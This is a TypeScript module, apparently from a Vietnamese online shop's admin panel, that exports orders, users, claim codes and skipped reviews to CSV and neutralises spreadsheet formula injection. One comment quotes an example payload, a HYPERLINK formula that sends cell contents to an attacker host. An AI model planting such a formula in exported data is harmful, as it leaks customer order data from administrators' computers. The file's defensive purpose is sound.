import type { AdminOrder, AdminUser, ExternalReviewImportItem } from './admin-client';
import { pointsSummary } from './checkout-points';
import { gomdonStatusLabel } from './recycling';

/** Ký tự mở đầu khiến Excel/Google Sheets coi ô là CÔNG THỨC. */
const FORMULA_START = /^[=+\-@\t\r]/;

/**
 * File này chứa ghi chú do khách tự nhập. Không vô hiệu hoá công thức thì một ghi chú kiểu
 * `=HYPERLINK("https://kẻ-xấu/?d="&A1,"Bấm vào")` sẽ chạy ngay trên máy quản trị viên khi họ mở
 * file vừa xuất — đọc được cả bảng dữ liệu đơn hàng bên cạnh. Thêm dấu nháy đơn ở đầu để Excel
 * đọc như văn bản (dấu này không hiện trong ô).
 */
function escapeCsvCell(value: unknown): string {
  if (value === null || value === undefined) return '';
  let str = String(value);
  if (FORMULA_START.test(str)) str = `'${str}`;
  if (str.includes(',') || str.includes('"') || str.includes('\n') || str.includes('\r')) {
    return `"${str.replace(/"/g, '""')}"`;
  }
  return str;
}

/** SĐT toàn số: ghi thành văn bản ="0910087109" để Excel không đọc thành số rồi bỏ số 0 đầu. */
function escapeCsvText(value: string | null | undefined): string {
  if (value && /^\+?\d+$/.test(value)) return `"=""${value}"""`;
  return escapeCsvCell(value ?? '');
}

export const ORDER_STATUS_LABELS: Record<string, string> = {
  PENDING_PAYMENT: 'Chờ thanh toán',
  CONFIRMED: 'Đã xác nhận',
  PACKED: 'Đã đóng gói',
  SHIPPING: 'Đang vận chuyển',
  DELIVERED: 'Đã giao hàng',
  CANCELLED: 'Đã huỷ',
  RETURNED: 'Đã trả hàng',
};

export const PAYMENT_METHOD_LABELS: Record<string, string> = {
  COD: 'COD (Tiền mặt)',
  ZALOPAY: 'ZaloPay',
  BANK_TRANSFER: 'Chuyển khoản',
  WALLET: 'Ví Tubu',
  XU: 'Xu cũ (đã gộp Điểm Xanh)',
};

/** "Có · <trạng thái vận đơn> · <mã BestExpress>" — để kho/CSKH lọc đơn thu gom trong Excel. */
function recyclingCell(o: AdminOrder): string {
  if (!o.hasRecyclingPickup) return '';
  return ['Có', gomdonStatusLabel(o.gomdonStatus).label, o.gomdonPartnerCode ?? ''].filter(Boolean).join(' · ');
}

export function generateOrdersCsvString(orders: AdminOrder[]): string {
  const headers = [
    'Mã đơn hàng',
    'Khách hàng',
    'Số điện thoại',
    'Tổng tiền (VNĐ)',
    'Phương thức TT',
    'Trạng thái',
    'Ghi chú',
    'Số sản phẩm',
    'Ngày tạo',
    'Thu kèm Gomdon',
  ];

  const rows = orders.map((o) => {
    const itemCount = o.items ? o.items.reduce((sum, item) => sum + item.quantity, 0) : 0;
    return [
      escapeCsvCell(o.code),
      escapeCsvCell(o.user?.fullName ?? 'Khách lẻ'),
      escapeCsvText(o.user?.phone),
      escapeCsvCell(o.total),
      escapeCsvCell(PAYMENT_METHOD_LABELS[o.paymentMethod] ?? o.paymentMethod),
      escapeCsvCell(ORDER_STATUS_LABELS[o.status] ?? o.status),
      escapeCsvCell(o.note ?? ''),
      escapeCsvCell(itemCount),
      escapeCsvCell(new Date(o.createdAt).toLocaleString('vi-VN')),
      escapeCsvCell(recyclingCell(o)),
    ].join(',');
  });

  return [headers.join(','), ...rows].join('\r\n');
}

export function generateUsersCsvString(users: AdminUser[]): string {
  const headers = ['User ID', 'Họ và tên', 'Số điện thoại', 'Vai trò', 'Điểm tích luỹ', 'Trong đó không hết hạn', 'Ngày tham gia'];

  const rows = users.map((u) => {
    const pts = pointsSummary({ pointsBalance: u.pointsBalance ?? 0, pointsConvertedBalance: u.pointsConvertedBalance });
    return [
      escapeCsvCell(u.id),
      escapeCsvCell(u.fullName ?? 'Chưa cập nhật'),
      escapeCsvText(u.phone),
      escapeCsvCell(u.role),
      escapeCsvCell(pts.total),
      escapeCsvCell(pts.converted),
      escapeCsvCell(new Date(u.createdAt).toLocaleString('vi-VN')),
    ].join(',');
  });

  return [headers.join(','), ...rows].join('\r\n');
}

/** File in thẻ QR hộp hàng: mỗi dòng một mã và link nhận mã (nhà in trộn cột url thành QR). */
export function generateClaimCodesCsv(codes: { code: string; url: string }[]): string {
  return [['code', 'url'].join(','), ...codes.map((c) => [escapeCsvCell(c.code), escapeCsvCell(c.url)].join(','))].join('\r\n');
}

/** Dòng đánh giá sàn bị bỏ qua khi nhập, để đối chiếu ngoài hệ thống. Chữ khách đi qua escapeCsvCell (chặn công thức). */
export function generateSkippedReviewsCsv(rows: { index: number; reason: string; item: ExternalReviewImportItem }[]): string {
  const header = ['STT', 'Mã đánh giá', 'Sản phẩm', 'SKU', 'Phân loại tin', 'Sao', 'Nội dung', 'Số ảnh', 'Lý do bỏ qua'].join(',');
  const lines = rows.map((r) =>
    [r.index + 1, r.item.externalReviewId, r.item.productSlug ?? '', r.item.sku ?? '', r.item.variantLabel ?? '', r.item.rating, r.item.comment, r.item.images?.length ?? 0, r.reason]
      .map(escapeCsvCell)
      .join(','),
  );
  return [header, ...lines].join('\n');
}

export function downloadCsvFile(csvContent: string, filename: string): void {
  if (typeof window === 'undefined') return;
  const blob = new Blob(['\uFEFF' + csvContent], { type: 'text/csv;charset=utf-8;' });
  const url = URL.createObjectURL(blob);
  const link = document.createElement('a');
  link.setAttribute('href', url);
  link.setAttribute('download', filename);
  document.body.appendChild(link);
  link.click();
  document.body.removeChild(link);
  URL.revokeObjectURL(url);
}

export function exportOrdersToCsv(orders: AdminOrder[], filename?: string): void {
  const name = filename ?? `danh-sach-don-hang-${new Date().toISOString().slice(0, 10)}.csv`;
  const csv = generateOrdersCsvString(orders);
  downloadCsvFile(csv, name);
}

export function exportUsersToCsv(users: AdminUser[], filename?: string): void {
  const name = filename ?? `danh-sach-nguoi-dung-${new Date().toISOString().slice(0, 10)}.csv`;
  const csv = generateUsersCsvString(users);
  downloadCsvFile(csv, name);
}
